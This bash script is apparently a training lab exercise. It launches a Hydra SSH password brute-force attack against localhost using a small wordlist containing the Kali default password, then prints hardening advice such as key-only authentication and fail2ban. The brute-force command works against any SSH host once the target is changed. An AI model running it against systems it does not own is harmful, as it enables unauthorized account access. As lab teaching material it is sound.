#!/usr/bin/env bash
# =============================================================================
# hydra_brute_force.sh
# Lab 4: SSH Brute Force Simulation with Hydra
#
# ⚠️  RUN ONLY AGAINST YOUR OWN LAB VM — NEVER AGAINST SYSTEMS YOU DON'T OWN
#
# This simulates an attacker trying a short password list against an SSH service.
# The target is localhost (127.0.0.1) using the current Kali user account.
#
# Usage: bash hydra_brute_force.sh
# Requirements: hydra, openssh-server running locally
# =============================================================================
set -euo pipefail

TARGET="127.0.0.1"
PORT="22"
USERNAME="${USER}"           # Current logged-in user
WORDLIST="hydra_passwords.txt"

echo "========================================"
echo "  Lab 4: Hydra SSH Brute Force Demo"
echo "========================================"
echo "  ⚠  Target: $TARGET:$PORT (localhost only — lab use)"
echo "  ⚠  User:   $USERNAME"
echo ""

# ── Check prerequisites ───────────────────────────────────────────────────────
command -v hydra >/dev/null 2>&1 || { echo "ERROR: hydra not installed. Run: sudo apt install hydra"; exit 1; }

# Check SSH is running
if ! systemctl is-active --quiet ssh 2>/dev/null && \
   ! systemctl is-active --quiet sshd 2>/dev/null; then
    echo "Starting SSH server..."
    sudo systemctl start ssh 2>/dev/null || sudo systemctl start sshd 2>/dev/null || \
        { echo "ERROR: SSH server not running. Run: sudo systemctl start ssh"; exit 1; }
fi
echo "[*] SSH server: running on $TARGET:$PORT"

# ── Create password list (contains the correct password + wrong ones) ─────────
echo ""
echo "[1] Creating wordlist ($WORDLIST) ..."
cat > "$WORDLIST" << 'EOF'
wrongpassword1
letmein
iloveyou
sunshine
kali
EOF
# Append the actual current password hint — in lab, this is "kali" for Kali Linux default
echo "kali" >> "$WORDLIST"

echo "  Wordlist contents:"
cat "$WORDLIST" | sed 's/^/    /'

# ── Run Hydra ─────────────────────────────────────────────────────────────────
echo ""
echo "[2] Running Hydra against ssh://$TARGET:$PORT ..."
echo "    Command: hydra -l $USERNAME -P $WORDLIST $TARGET ssh -t 4 -V"
echo ""

hydra -l "$USERNAME" \
      -P "$WORDLIST" \
      "$TARGET" ssh \
      -s "$PORT" \
      -t 4 \
      -V \
      -f 2>/dev/null || true

echo ""
echo "[3] Interpretation:"
echo "    [22][ssh] host: $TARGET — a successful password attempt appears above."
echo "    In real attacks, Hydra tries millions of passwords from rockyou.txt."
echo ""
echo "Mitigations:"
echo "  1. Disable password auth — use SSH key pairs only"
echo "     (sshd_config: PasswordAuthentication no)"
echo "  2. Install fail2ban — bans IPs after N failed attempts"
echo "  3. Move SSH to a non-standard port (security through obscurity)"
echo "  4. Use AllowUsers / AllowGroups to restrict who can SSH in"
echo "  5. Set LoginGraceTime and MaxAuthTries in sshd_config"

# Cleanup
rm -f "$WORDLIST"
